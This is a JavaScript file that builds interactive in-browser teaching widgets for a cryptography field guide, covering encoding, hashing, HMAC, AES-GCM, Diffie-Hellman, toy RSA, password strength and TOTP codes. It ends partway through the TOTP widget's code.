/* ==========================================================================
   Field Guide - interactive playgrounds
   Turns <div class="play" data-play="NAME"></div> into a small widget that
   runs entirely in the browser (Web Crypto + BigInt); nothing is sent
   anywhere. Loaded on demand by site.js. Add a widget with
   PLAY.name = function (box, opts) { ... } and list it in AUTHORING.md.
   ========================================================================== */
(function () {
  'use strict';

  var PLAY = {};
  var subtle = window.crypto && window.crypto.subtle;
  var te = new TextEncoder(), td = new TextDecoder();

  /* ---------- helpers ---------- */
  function esc(s) { return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;'); }
  function $(sel, ctx) { return ctx.querySelector(sel); }
  function $all(sel, ctx) { return Array.prototype.slice.call(ctx.querySelectorAll(sel)); }
  function hex(buf) { return Array.prototype.map.call(new Uint8Array(buf), function (b) { return ('0' + b.toString(16)).slice(-2); }).join(''); }
  function bytesToBin(bytes) { var s = ''; for (var i = 0; i < bytes.length; i++) s += String.fromCharCode(bytes[i]); return s; }
  function b64(bytes) { return btoa(bytesToBin(new Uint8Array(bytes))); }
  function b64url(bytes) { return b64(bytes).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, ''); }
  function fromB64(str) {
    var s = String(str).trim().replace(/-/g, '+').replace(/_/g, '/').replace(/\s+/g, '');
    while (s.length % 4) s += '=';
    var bin = atob(s), out = new Uint8Array(bin.length);
    for (var i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
    return out;
  }
  function fromHex(h) {
    h = h.replace(/[^0-9a-f]/gi, '');
    if (h.length % 2) throw new Error('odd number of hex digits');
    var out = new Uint8Array(h.length / 2);
    for (var i = 0; i < out.length; i++) out[i] = parseInt(h.substr(i * 2, 2), 16);
    return out;
  }
  function needCrypto(box) {
    if (subtle) return false;
    $('.play-body', box).innerHTML = '<p class="play-msg bad">This playground needs the browser\'s Web Crypto API, which is only available on pages served over HTTPS, from localhost or from a local file. Open the guide that way and reload.</p>';
    return true;
  }
  function frame(box, title, html) {
    box.innerHTML = '<div class="play-head"><span class="play-badge">Try it</span><strong>' + esc(title) + '</strong>' +
      '<span class="play-note">Runs in your browser. Nothing is sent anywhere.</span></div><div class="play-body">' + html + '</div>';
    box.classList.add('is-ready');
  }
  function debounce(fn, ms) { var t; return function () { clearTimeout(t); t = setTimeout(fn, ms || 120); }; }
  function opt(box, name, dflt) { var v = box.getAttribute('data-' + name); return v == null || v === '' ? dflt : v; }
  var uid = 0;
  function id(p) { uid += 1; return 'pg-' + p + '-' + uid; }

  /* BigInt maths for the toy public-key widgets */
  function modpow(b, e, m) {
    var r = 1n; b %= m; if (b < 0n) b += m;
    while (e > 0n) { if (e & 1n) r = (r * b) % m; e >>= 1n; b = (b * b) % m; }
    return r;
  }
  function gcd(a, b) { while (b) { var t = a % b; a = b; b = t; } return a < 0n ? -a : a; }
  function modinv(a, m) {
    var r0 = m, r1 = a % m, s0 = 0n, s1 = 1n;
    while (r1 !== 0n) { var q = r0 / r1, t = r0 - q * r1; r0 = r1; r1 = t; t = s0 - q * s1; s0 = s1; s1 = t; }
    if (r0 !== 1n) return null;
    return ((s0 % m) + m) % m;
  }
  function isProbablePrime(n) {
    if (n < 2n) return false;
    var small = [2n, 3n, 5n, 7n, 11n, 13n, 17n, 19n, 23n, 29n, 31n, 37n];
    for (var i = 0; i < small.length; i++) { if (n === small[i]) return true; if (n % small[i] === 0n) return false; }
    var d = n - 1n, s = 0;
    while ((d & 1n) === 0n) { d >>= 1n; s++; }
    for (var k = 0; k < small.length; k++) {
      var x = modpow(small[k], d, n);
      if (x === 1n || x === n - 1n) continue;
      var comp = true;
      for (var r = 1; r < s; r++) { x = (x * x) % n; if (x === n - 1n) { comp = false; break; } }
      if (comp) return false;
    }
    return true;
  }
  function big(v) { try { var s = String(v).trim(); return /^\d+$/.test(s) ? BigInt(s) : null; } catch (e) { return null; } }
  function randBig(max) { // uniform-ish in [2, max)
    var bytes = new Uint8Array(Math.ceil(max.toString(16).length / 2) + 8);
    crypto.getRandomValues(bytes);
    return 2n + (BigInt('0x' + hex(bytes)) % (max - 2n));
  }

  /* ======================================================================
     encode: encoding is not encryption
     ====================================================================== */
  PLAY.encode = function (box) {
    var i1 = id('enc');
    frame(box, 'Encoding is reversible by anyone', '' +
      '<label class="play-label" for="' + i1 + '">Your text</label>' +
      '<textarea class="play-input" id="' + i1 + '" rows="2" spellcheck="false"></textarea>' +
      '<dl class="play-out">' +
        '<dt>Base64</dt><dd><code data-o="b64"></code></dd>' +
        '<dt>Base64url</dt><dd><code data-o="b64url"></code></dd>' +
        '<dt>Hex</dt><dd><code data-o="hex"></code></dd>' +
        '<dt>URL encoded</dt><dd><code data-o="url"></code></dd>' +
      '</dl>' +
      '<p class="play-label">Decode something</p>' +
      '<div class="play-row"><select class="play-select" data-f="fmt" aria-label="Format to decode">' +
        '<option value="b64">Base64 or Base64url</option><option value="hex">Hex</option><option value="url">URL encoded</option></select>' +
      '<input class="play-input" data-f="dec" spellcheck="false" aria-label="Encoded text" value="SGVsbG8sIGV2ZXJ5b25lIGNhbiByZWFkIHRoaXM="></div>' +
      '<p class="play-result" data-o="decoded"></p>' +
      '<p class="play-msg">No key was needed for any of this. Encoding changes how data is written down so it survives transport; it hides nothing.</p>');
    var input = $('#' + i1, box);
    input.value = opt(box, 'value', 'Attack at dawn!');
    function run() {
      var bytes = te.encode(input.value);
      $('[data-o=b64]', box).textContent = b64(bytes) || ' ';
      $('[data-o=b64url]', box).textContent = b64url(bytes) || ' ';
      $('[data-o=hex]', box).textContent = hex(bytes) || ' ';
      $('[data-o=url]', box).textContent = encodeURIComponent(input.value) || ' ';
    }
    function dec() {
      var v = $('[data-f=dec]', box).value, f = $('[data-f=fmt]', box).value, out = $('[data-o=decoded]', box);
      try {
        var text = f === 'b64' ? td.decode(fromB64(v)) : f === 'hex' ? td.decode(fromHex(v)) : decodeURIComponent(v);
        out.className = 'play-result ok'; out.textContent = 'Decoded: ' + text;
      } catch (e) { out.className = 'play-result bad'; out.textContent = 'That is not valid ' + (f === 'b64' ? 'Base64' : f === 'hex' ? 'hex' : 'URL encoding') + '.'; }
    }
    input.addEventListener('input', run);
    $('[data-f=dec]', box).addEventListener('input', dec);
    $('[data-f=fmt]', box).addEventListener('change', dec);
    run(); dec();
  };

  /* ======================================================================
     hash: digests and the avalanche effect
     ====================================================================== */
  PLAY.hash = function (box) {
    var a = id('ha'), b = id('hb');
    frame(box, 'Hash two almost identical inputs', '' +
      '<div class="play-row"><label class="play-label" for="' + a + '-alg">Algorithm</label>' +
      '<select class="play-select" id="' + a + '-alg"><option>SHA-256</option><option>SHA-384</option><option>SHA-512</option><option value="SHA-1">SHA-1 (broken, for comparison)</option></select></div>' +
      '<label class="play-label" for="' + a + '">Input A</label><input class="play-input" id="' + a + '" spellcheck="false">' +
      '<p class="play-digest" data-o="da"></p>' +
      '<label class="play-label" for="' + b + '">Input B (change one character)</label><input class="play-input" id="' + b + '" spellcheck="false">' +
      '<p class="play-digest" data-o="db"></p>' +
      '<div class="play-bits" data-o="bits" aria-hidden="true"></div>' +
      '<p class="play-result" data-o="sum"></p>');
    if (needCrypto(box)) return;
    var ia = $('#' + a, box), ib = $('#' + b, box), alg = $('#' + a + '-alg', box);
    var start = opt(box, 'value', 'hello world');
    ia.value = start;
    ib.value = start.charAt(0).toUpperCase() === start.charAt(0) ? start.charAt(0).toLowerCase() + start.slice(1) : start.charAt(0).toUpperCase() + start.slice(1);
    var run = debounce(function () {
      Promise.all([subtle.digest(alg.value, te.encode(ia.value)), subtle.digest(alg.value, te.encode(ib.value))]).then(function (d) {
        var ha = hex(d[0]), hb = hex(d[1]), x = '', y = '';
        for (var i = 0; i < ha.length; i++) {
          var same = ha[i] === hb[i];
          x += same ? ha[i] : '<mark>' + ha[i] + '</mark>';
          y += same ? hb[i] : '<mark>' + hb[i] + '</mark>';
        }
        $('[data-o=da]', box).innerHTML = x; $('[data-o=db]', box).innerHTML = y;
        var A = new Uint8Array(d[0]), B = new Uint8Array(d[1]), diff = 0, bars = '';
        for (var j = 0; j < A.length; j++) {
          for (var k = 7; k >= 0; k--) {
            var on = ((A[j] ^ B[j]) >> k) & 1; diff += on;
            bars += '<i' + (on ? ' class="on"' : '') + '></i>';
          }
        }
        $('[data-o=bits]', box).innerHTML = bars;
        var total = A.length * 8;
        $('[data-o=sum]', box).innerHTML = ia.value === ib.value
          ? 'Same input, same digest, every time. That is what makes hashes useful for checking integrity.'
          : '<strong>' + diff + ' of ' + total + ' bits differ</strong> (' + Math.round(diff / total * 100) + '%). A good hash flips about half the bits for any change, so the digest gives no hint about how similar the inputs were. The output is always ' + (total / 4) + ' hex characters, whether you hash one letter or a whole film.';
      });
    }, 60);
    [ia, ib].forEach(function (el) { el.addEventListener('input', run); });
    alg.addEventListener('change', run);
    run();
  };

  /* ======================================================================
     hmac: message authentication with a shared secret
     ====================================================================== */
  function hmacSha256(secret, msg) {
    return subtle.importKey('raw', te.encode(secret), { name: 'HMAC', hash: 'SHA-256' }, false, ['sign'])
      .then(function (k) { return subtle.sign('HMAC', k, te.encode(msg)); });
  }
  PLAY.hmac = function (box) {
    var s = id('hm');
    frame(box, 'Sign a message with a shared secret, then tamper with it', '' +
      '<div class="play-cols">' +
        '<div class="play-col"><p class="play-col-title">Sender</p>' +
          '<label class="play-label" for="' + s + '-m">Message</label><textarea class="play-input" id="' + s + '-m" rows="3" spellcheck="false"></textarea>' +
          '<label class="play-label" for="' + s + '-k">Shared secret</label><input class="play-input secret" id="' + s + '-k" spellcheck="false">' +
          '<p class="play-label">Signature sent with the message (HMAC-SHA256, hex)</p><p class="play-digest" data-o="sig"></p></div>' +
        '<div class="play-col"><p class="play-col-title">Receiver</p>' +
          '<label class="play-label" for="' + s + '-rm">Message as received (try editing it)</label><textarea class="play-input" id="' + s + '-rm" rows="3" spellcheck="false"></textarea>' +
          '<label class="play-label" for="' + s + '-rk">Receiver\'s copy of the secret</label><input class="play-input secret" id="' + s + '-rk" spellcheck="false">' +
          '<p class="play-label">Signature the receiver computes</p><p class="play-digest" data-o="rsig"></p>' +
          '<p class="play-result" data-o="verdict"></p></div>' +
      '</div>');
    if (needCrypto(box)) return;
    var m = $('#' + s + '-m', box), k = $('#' + s + '-k', box), rm = $('#' + s + '-rm', box), rk = $('#' + s + '-rk', box);
    m.value = rm.value = opt(box, 'message', '{"order": 42, "amount": "19.99", "status": "paid"}');
    k.value = rk.value = opt(box, 'secret', 'whsec_demo_9f3a1c');
    var lastSender = m.value;
    var run = debounce(function () {
      if (rm.value === lastSender) rm.value = m.value; // keep in sync until the reader edits the received copy
      lastSender = m.value;
      Promise.all([hmacSha256(k.value, m.value), hmacSha256(rk.value, rm.value)]).then(function (r) {
        var a = hex(r[0]), b = hex(r[1]);
        $('[data-o=sig]', box).textContent = a;
        $('[data-o=rsig]', box).textContent = b;
        var v = $('[data-o=verdict]', box);
        if (a === b) { v.className = 'play-result ok'; v.textContent = 'Signatures match: the message came from someone who knows the secret and was not changed on the way.'; }
        else { v.className = 'play-result bad'; v.textContent = 'Signatures differ: reject the message. Either it was changed in transit or the sender does not know the secret. (Real code compares with a constant-time function.)'; }
      });
    }, 80);
    [m, k, rm, rk].forEach(function (el) { el.addEventListener('input', run); });
    run();
  };

  /* ======================================================================
     aes: authenticated encryption with a passphrase
     ====================================================================== */
  var PBKDF2_ITER = 600000;
  function deriveKey(pass, salt) {
    return subtle.importKey('raw', te.encode(pass), 'PBKDF2', false, ['deriveKey']).then(function (base) {
      return subtle.deriveKey({ name: 'PBKDF2', salt: salt, iterations: PBKDF2_ITER, hash: 'SHA-256' }, base, { name: 'AES-GCM', length: 256 }, false, ['encrypt', 'decrypt']);
    });
  }
  PLAY.aes = function (box) {
    var s = id('aes');
    frame(box, 'Encrypt and decrypt with AES-256-GCM', '' +
      '<label class="play-label" for="' + s + '-p">Plaintext</label><textarea class="play-input" id="' + s + '-p" rows="2" spellcheck="false"></textarea>' +
      '<label class="play-label" for="' + s + '-k">Passphrase (turned into a 256-bit key with PBKDF2-SHA256, ' + PBKDF2_ITER.toLocaleString('en') + ' iterations)</label>' +
      '<input class="play-input secret" id="' + s + '-k" spellcheck="false" value="correct horse battery staple">' +
      '<div class="play-row"><button type="button" class="play-btn" data-a="enc">Encrypt</button><span class="play-hint">Press it twice: the output changes every time because the salt and IV are random.</span></div>' +
      '<dl class="play-out"><dt>Salt</dt><dd><code data-o="salt"></code></dd><dt>IV (nonce)</dt><dd><code data-o="iv"></code></dd>' +
      '<dt>Ciphertext + tag</dt><dd><code data-o="ct"></code></dd></dl>' +
      '<label class="play-label" for="' + s + '-c">Packed message to decrypt: Base64 of salt, IV and ciphertext</label>' +
      '<textarea class="play-input" id="' + s + '-c" rows="2" spellcheck="false"></textarea>' +
      '<label class="play-label" for="' + s + '-dk">Passphrase used to decrypt</label><input class="play-input secret" id="' + s + '-dk" spellcheck="false" value="correct horse battery staple">' +
      '<div class="play-row"><button type="button" class="play-btn" data-a="dec">Decrypt</button><button type="button" class="play-btn ghost" data-a="tamper">Flip one character</button></div>' +
      '<p class="play-result" data-o="out"></p>');
    if (needCrypto(box)) return;
    var p = $('#' + s + '-p', box), k = $('#' + s + '-k', box), c = $('#' + s + '-c', box), dk = $('#' + s + '-dk', box), out = $('[data-o=out]', box);
    p.value = opt(box, 'value', 'The vault code is 4-8-15-16-23-42');
    function enc() {
      var salt = crypto.getRandomValues(new Uint8Array(16)), iv = crypto.getRandomValues(new Uint8Array(12));
      out.className = 'play-result'; out.textContent = 'Deriving the key and encrypting...';
      deriveKey(k.value, salt).then(function (key) { return subtle.encrypt({ name: 'AES-GCM', iv: iv }, key, te.encode(p.value)); }).then(function (ct) {
        $('[data-o=salt]', box).textContent = hex(salt);
        $('[data-o=iv]', box).textContent = hex(iv);
        $('[data-o=ct]', box).textContent = b64(ct);
        var packed = new Uint8Array(16 + 12 + ct.byteLength);
        packed.set(salt, 0); packed.set(iv, 16); packed.set(new Uint8Array(ct), 28);
        c.value = b64(packed);
        out.className = 'play-result ok';
        out.textContent = 'Encrypted ' + te.encode(p.value).length + ' bytes into ' + ct.byteLength + ' bytes: the extra 16 are the authentication tag that detects tampering.';
      });
    }
    function dec() {
      var packed;
      try { packed = fromB64(c.value); } catch (e) { out.className = 'play-result bad'; out.textContent = 'That is not valid Base64.'; return; }
      if (packed.length < 28 + 16) { out.className = 'play-result bad'; out.textContent = 'Too short to be a packed message.'; return; }
      out.className = 'play-result'; out.textContent = 'Deriving the key and decrypting...';
      deriveKey(dk.value, packed.slice(0, 16)).then(function (key) {
        return subtle.decrypt({ name: 'AES-GCM', iv: packed.slice(16, 28) }, key, packed.slice(28));
      }).then(function (pt) {
        out.className = 'play-result ok'; out.textContent = 'Decrypted and authenticated: ' + td.decode(pt);
      }, function () {
        out.className = 'play-result bad'; out.textContent = 'Decryption refused: the authentication tag does not match. Either the passphrase is wrong or the ciphertext was changed. AES-GCM never hands back tampered plaintext.';
      });
    }
    function tamper() {
      var v = c.value; if (!v) return;
      var i = Math.min(v.length - 6, 40 + Math.floor(Math.random() * Math.max(1, v.length - 50)));
      var ch = v.charAt(i) === 'A' ? 'B' : 'A';
      c.value = v.slice(0, i) + ch + v.slice(i + 1);
      out.className = 'play-result'; out.textContent = 'Changed character ' + (i + 1) + '. Now press Decrypt.';
    }
    $('[data-a=enc]', box).addEventListener('click', enc);
    $('[data-a=dec]', box).addEventListener('click', dec);
    $('[data-a=tamper]', box).addEventListener('click', tamper);
    enc();
  };

  /* ======================================================================
     dh: Diffie-Hellman with numbers you can follow
     ====================================================================== */
  PLAY.dh = function (box) {
    var s = id('dh');
    frame(box, 'Agree on a secret in public', '' +
      '<div class="play-row wrap">' +
        '<label class="play-mini">Prime p <input class="play-input num" data-f="p" inputmode="numeric"></label>' +
        '<label class="play-mini">Generator g <input class="play-input num" data-f="g" inputmode="numeric"></label>' +
        '<button type="button" class="play-btn ghost" data-a="small">Small numbers</button>' +
        '<button type="button" class="play-btn ghost" data-a="large">Realistic size</button>' +
      '</div>' +
      '<div class="play-cols three">' +
        '<div class="play-col"><p class="play-col-title">Alice</p>' +
          '<label class="play-mini">Private a <input class="play-input num secret" data-f="a" inputmode="numeric"></label>' +
          '<p class="play-eq">A = g<sup>a</sup> mod p</p><p class="play-val pub" data-o="A"></p>' +
          '<p class="play-eq">secret = B<sup>a</sup> mod p</p><p class="play-val shared" data-o="sa"></p></div>' +
        '<div class="play-col wire"><p class="play-col-title">The public network</p><p class="play-hint">Eve can see all of this:</p>' +
          '<p class="play-wire">p = <span data-o="wp"></span></p><p class="play-wire">g = <span data-o="wg"></span></p>' +
          '<p class="play-wire">A = <span data-o="wA"></span></p><p class="play-wire">B = <span data-o="wB"></span></p></div>' +
        '<div class="play-col"><p class="play-col-title">Bob</p>' +
          '<label class="play-mini">Private b <input class="play-input num secret" data-f="b" inputmode="numeric"></label>' +
          '<p class="play-eq">B = g<sup>b</sup> mod p</p><p class="play-val pub" data-o="B"></p>' +
          '<p class="play-eq">secret = A<sup>b</sup> mod p</p><p class="play-val shared" data-o="sb"></p></div>' +
      '</div><p class="play-result" data-o="res"></p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); };
    function setSmall() { f('p').value = opt(box, 'p', '23'); f('g').value = opt(box, 'g', '5'); f('a').value = '6'; f('b').value = '15'; run(); }
    function setLarge() {
      var p = 18446744073709551557n; // largest prime below 2^64
      f('p').value = p.toString(); f('g').value = '2'; f('a').value = randBig(p - 1n).toString(); f('b').value = randBig(p - 1n).toString(); run();
    }
    function run() {
      var p = big(f('p').value), g = big(f('g').value), a = big(f('a').value), b = big(f('b').value), res = $('[data-o=res]', box);
      if (!p || !g || !a || !b || p < 5n) { res.className = 'play-result bad'; res.textContent = 'Use whole numbers, with p of at least 5.'; return; }
      var A = modpow(g, a, p), B = modpow(g, b, p), sa = modpow(B, a, p), sb = modpow(A, b, p);
      $('[data-o=A]', box).textContent = A; $('[data-o=B]', box).textContent = B;
      $('[data-o=sa]', box).textContent = sa; $('[data-o=sb]', box).textContent = sb;
      $('[data-o=wp]', box).textContent = p; $('[data-o=wg]', box).textContent = g;
      $('[data-o=wA]', box).textContent = A; $('[data-o=wB]', box).textContent = B;
      var prime = isProbablePrime(p);
      if (!prime) { res.className = 'play-result bad'; res.textContent = p + ' is not prime, so this is not real Diffie-Hellman. Pick a prime p.'; return; }
      res.className = 'play-result ok';
      res.innerHTML = 'Both sides computed <strong>' + sa + '</strong> without ever sending it. To find it, Eve would need a or b, which means solving a discrete logarithm. ' +
        (p < 1000000n ? 'With numbers this small she can just try them all; press <em>Realistic size</em>.' : 'Real systems use 2048-bit groups or the X25519 curve, far beyond this 64-bit example.');
    }
    ['p', 'g', 'a', 'b'].forEach(function (n) { f(n).addEventListener('input', debounce(run, 150)); });
    $('[data-a=small]', box).addEventListener('click', setSmall);
    $('[data-a=large]', box).addEventListener('click', setLarge);
    setSmall();
  };

  /* ======================================================================
     rsa: textbook RSA with small primes
     ====================================================================== */
  PLAY.rsa = function (box) {
    frame(box, 'Build a (tiny) RSA key pair', '' +
      '<div class="play-row wrap">' +
        '<label class="play-mini">Prime p <input class="play-input num secret" data-f="p" inputmode="numeric"></label>' +
        '<label class="play-mini">Prime q <input class="play-input num secret" data-f="q" inputmode="numeric"></label>' +
        '<label class="play-mini">Public exponent e <input class="play-input num" data-f="e" inputmode="numeric" value="17"></label>' +
      '</div>' +
      '<dl class="play-out"><dt>Modulus n = p &times; q</dt><dd><code data-o="n"></code></dd>' +
        '<dt>&phi;(n) = (p&minus;1)(q&minus;1)</dt><dd><code data-o="phi"></code></dd>' +
        '<dt>Private exponent d</dt><dd><code class="secret" data-o="d"></code></dd></dl>' +
      '<p class="play-keys"><span class="pub">Public key: (n, e) = <span data-o="pub"></span></span> <span class="priv">Private key: d = <span data-o="priv"></span></span></p>' +
      '<div class="play-row wrap"><label class="play-mini">Message m (a number smaller than n) <input class="play-input num" data-f="m" inputmode="numeric" value="65"></label></div>' +
      '<div class="play-cols"><div class="play-col"><p class="play-col-title">Encrypt with the public key</p>' +
        '<p class="play-eq">c = m<sup>e</sup> mod n = <strong data-o="c"></strong></p>' +
        '<p class="play-eq">decrypt: c<sup>d</sup> mod n = <strong data-o="m2"></strong></p></div>' +
      '<div class="play-col"><p class="play-col-title">Sign with the private key</p>' +
        '<p class="play-eq">s = m<sup>d</sup> mod n = <strong data-o="s"></strong></p>' +
        '<p class="play-eq">verify: s<sup>e</sup> mod n = <strong data-o="v"></strong></p></div></div>' +
      '<p class="play-result" data-o="res"></p>');
    var f = function (n) { return $('[data-f=' + n + ']', box); };
    f('p').value = opt(box, 'p', '61'); f('q').value = opt(box, 'q', '53');
    function run() {
      var p = big(f('p').value), q = big(f('q').value), e = big(f('e').value), m = big(f('m').value), res = $('[data-o=res]', box);
      var outs = ['n', 'phi', 'd', 'pub', 'priv', 'c', 'm2', 's', 'v'];
      function clear() { outs.forEach(function (o) { $('[data-o=' + o + ']', box).textContent = '-'; }); }
      if (!p || !q || !e || m == null) { clear(); res.className = 'play-result bad'; res.textContent = 'Fill in whole numbers.'; return; }
      if (!isProbablePrime(p) || !isProbablePrime(q) || p === q) { clear(); res.className = 'play-result bad'; res.textContent = 'p and q must be two different primes (try 61 and 53, or 1009 and 1013).'; return; }
      var n = p * q, phi = (p - 1n) * (q - 1n);
      if (gcd(e, phi) !== 1n || e < 3n) { clear(); res.className = 'play-result bad'; res.textContent = 'e must be at least 3 and share no factor with φ(n) = ' + phi + '. Try 17 or 65537.'; return; }
      if (m >= n) { clear(); res.className = 'play-result bad'; res.textContent = 'The message must be smaller than n = ' + n + '.'; return; }
      var d = modinv(e, phi), c = modpow(m, e, n), s = modpow(m, d, n);
      $('[data-o=n]', box).textContent = n; $('[data-o=phi]', box).textContent = phi; $('[data-o=d]', box).textContent = d;
      $('[data-o=pub]', box).textContent = '(' + n + ', ' + e + ')'; $('[data-o=priv]', box).textContent = d;
      $('[data-o=c]', box).textContent = c; $('[data-o=m2]', box).textContent = modpow(c, d, n);
      $('[data-o=s]', box).textContent = s; $('[data-o=v]', box).textContent = modpow(s, e, n);
      res.className = 'play-result ok';
      res.innerHTML = 'Anyone with (n, e) can encrypt to you or check your signatures; only d decrypts or signs. Breaking it means factoring n = ' + n +
        ' back into p and q, which is instant here. Real keys use primes over 1,500 digits long (RSA-3072) and padding such as OAEP and PSS; never use textbook RSA.';
    }
    ['p', 'q', 'e', 'm'].forEach(function (n) { f(n).addEventListener('input', debounce(run, 150)); });
    run();
  };

  /* ======================================================================
     password: strength and crack time
     ====================================================================== */
  var COMMON = ('123456 password 123456789 12345678 12345 qwerty 1234567 111111 123123 abc123 password1 1234 iloveyou 1q2w3e4r 000000 qwerty123 ' +
    'zaq12wsx dragon sunshine princess letmein 654321 monkey 27653 1qaz2wsx 123321 qwertyuiop superman asdfghjkl football baseball welcome admin ' +
    'login master hello freedom whatever qazwsx trustno1 starwars passw0rd p@ssw0rd password123 changeme secret shadow michael jennifer hunter2 ' +
    'charlie donald batman 121212 696969 mustang access flower solo loveme 7777777 888888 aa123456 summer2024 winter2024 spring2025 summer2025 ' +
    'autumn2025 welcome1 qwerty1 admin123 root toor test test123 guest').split(' ');
  var RATES = [
    ['Online, with rate limiting (10 guesses per second)', 10],
    ['Offline, fast unsalted hash such as MD5 (one modern GPU)', 1.6e11],
    ['Offline, SHA-256 (one modern GPU)', 2.2e10],
    ['Offline, bcrypt cost 12 (one modern GPU)', 1.4e3]
  ];
  function humanTime(sec) {
    if (sec < 1) return 'instantly';
    var units = [['second', 'seconds', 60], ['minute', 'minutes', 60], ['hour', 'hours', 24], ['day', 'days', 365],
      ['year', 'years', 100], ['century', 'centuries', 1e6]];
    var v = sec;
    for (var i = 0; i < units.length; i++) {
      if (v < units[i][2]) { var r = Math.round(v); return r + ' ' + (r === 1 ? units[i][0] : units[i][1]); }
      v /= units[i][2];
    }
    return 'longer than the age of the universe';
  }
  PLAY.password = function (box) {
    var s = id('pw');
    frame(box, 'How long would this password survive?', '' +
      '<label class="play-label" for="' + s + '">Type a password (an example, not one you use)</label>' +
      '<input class="play-input" id="' + s + '" spellcheck="false" autocomplete="off">' +
      '<div class="play-meter"><span data-o="bar"></span></div>' +
      '<p class="play-result" data-o="sum"></p>' +
      '<table class="play-table"><thead><tr><th>Attack</th><th>Average time to guess</th></tr></thead><tbody data-o="rows"></tbody></table>' +
      '<p class="play-msg">Order-of-magnitude estimates. Real crackers try dictionary words, names, dates and common substitutions first, so anything built from those falls much faster than its length suggests. Length beats complexity: four random words beat <code>P@ssw0rd!</code>.</p>');
    var input = $('#' + s, box);
    input.value = opt(box, 'value', 'Tr0ub4dor&3');
    function run() {
      var v = input.value, pool = 0;
      if (/[a-z]/.test(v)) pool += 26;
      if (/[A-Z]/.test(v)) pool += 26;
      if (/[0-9]/.test(v)) pool += 10;
      if (/[^a-zA-Z0-9\s]/.test(v)) pool += 33;
      if (/\s/.test(v)) pool += 1;
      if (/[^\x00-\x7f]/.test(v)) pool += 100;
      var bits = v.length && pool ? v.length * Math.log2(pool) : 0, note = '';
      var lower = v.toLowerCase();
      var base = lower.replace(/[0-9!@#$%^&*.?]+$/, '').replace(/^[0-9]+/, '');
      if (COMMON.indexOf(lower) !== -1) { bits = Math.min(bits, 4); note = 'This is on every list of common passwords. It would be one of the first guesses.'; }
      else if (base.length >= 4 && COMMON.indexOf(base.replace(/0/g, 'o').replace(/@/g, 'a').replace(/1/g, 'i').replace(/3/g, 'e').replace(/\$/g, 's')) !== -1) { bits = Math.min(bits, 18); note = 'A common password with a few changes. Crackers apply these substitutions and suffixes automatically.'; }
      else if (/^(.)\1+$/.test(v)) { bits = Math.min(bits, 6); note = 'One character repeated.'; }
      else if (/^(0123456789|1234567890|abcdefghij|qwertyuiop|asdfghjkl)/i.test(v) || /(.)\1\1\1/.test(v)) { bits *= 0.5; note = 'Sequences and repeats are guessed early.'; }
      else if (/^[A-Za-z]+[0-9]{1,4}[!?.]?$/.test(v) && v.length < 14) { bits = Math.min(bits, 30); note = 'Word plus digits is the most common pattern there is; crackers try it early.'; }
      var guesses = Math.pow(2, bits);
      var pct = Math.max(2, Math.min(100, bits / 90 * 100));
      var bar = $('[data-o=bar]', box);
      bar.style.width = pct + '%';
      bar.className = bits < 40 ? 'bad' : bits < 70 ? 'mid' : 'ok';
      $('[data-o=sum]', box).innerHTML = v ? '<strong>About ' + Math.round(bits) + ' bits</strong> of guessing work (' + v.length + ' characters from a pool of ' + pool + '). ' + note : 'Type something above.';
      $('[data-o=rows]', box).innerHTML = RATES.map(function (r) {
        return '<tr><td>' + r[0] + '</td><td>' + (v ? humanTime(guesses / 2 / r[1]) : '-') + '</td></tr>';
      }).join('');
    }
    input.addEventListener('input', run);
    run();
  };

  /* ======================================================================
     totp: a live authenticator code (RFC 6238)
     ====================================================================== */
  var B32 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
  function base32Decode(s) {
    s = s.toUpperCase().replace(/[\s=-]/g, '');
    var bits = 0, value = 0, out = [];
    for (var i = 0; i < s.length; i++) {
      var idx = B32.indexOf(s.charAt(i));
      if (idx < 0) throw new Error('not base32');
      value = (value << 5) | idx; bits += 5;
      if (bits >= 8) { out.push((value >>> (bits - 8)) & 255); bits -= 8; }
    }
    return new Uint8Array(out);
  }
  function base32Encode(bytes) {
    var bits = 0, value = 0, out = '';
    for (var i = 0; i < bytes.length; i++) {
      value = (value << 8) | bytes[i]; bits += 8;
      while (bits >= 5) { out += B32.charAt((value >>> (bits - 5)) & 31); bits -= 5; }
    }
    if (bits > 0) out += B32.charAt((value << (5 - bits)) & 31);
    return out;
  }
  PLAY.totp = function (box) {
    var s = id('totp');
    frame(box, 'Watch a one-time code being made', '' +
      '<div class="play-row wrap"><label class="play-mini grow">Shared secret (base32, the part inside the QR code) <input class="play-input secret" id="' + s + '" spellcheck="false"></label>' +
      '<button type="button" class="play-btn ghost" data-a="new">New secret</button></div>' +
      '<div class="totp-face"><svg viewBox="0 0 80 80" class="totp-ring" aria-hidden="true"><circle cx="40" cy="40" r="34" class="totp-track"/><circle cx="40" cy="40" r="34" class="totp-left" data-o="ring"/></svg>' +
      '<div><p class="totp-code" data-o="code" aria-live="polite">------</p><p class="play-hint" data-o="left"></p></div></div>' +
      '<ol class="totp-steps">' +
        '<li>Time step: <code data-o="t"></code> = floor(<code data-o="unix"></code> &divide; 30)</li>' +
        '<li>HMAC-SHA1(secret, time step) = <code class="totp-hmac" data-o="hmac"></code></li>' +
        '<li>The last hex digit, <code data-o="off"></code>, is an offset: take the 4 bytes starting at byte <span data-o="offn"></span> (highlighted) and drop the top bit: <code data-o="int"></code></li>' +
        '<li>Keep the last 6 digits: <code data-o="int2"></code> mod 1,000,000 = <strong data-o="code2"></strong></li>' +
      '</ol>' +
      '<p class="play-msg">Your phone and the server both run these steps with the same secret and the same clock, so they get the same code without talking to each other. Check it with <code>oathtool --totp -b <span data-o="sec"></span></code>.</p>');
    if (needCrypto(box)) return;
    var input = $('#' + s, box), key = null, keyFor = '', lastT = -1;
    input.value = opt(box, 'secret', 'JBSWY3DPEHPK3PXP');
    function newSecret() { input.value = base32Encode(crypto.getRandomValues(new Uint8Array(20))); lastT = -1; tick(); }
    function tick() {
      if (!document.body.contains(box)) { clearInterval(timer); return; }
      var now = Date.now() / 1000, T = Math.floor(now / 30), left = 30 - (now % 30);
      var ring = $('[data-o=ring]', box);
      ring.style.strokeDashoffset = String(213.6 * (1 - left / 30));
      ring.classList.toggle('low', left < 6);
      $('[data-o=left]', box).textContent = 'New code in ' + Math.ceil(left) + ' s';
      $('[data-o=unix]', box).textContent = Math.floor(now);
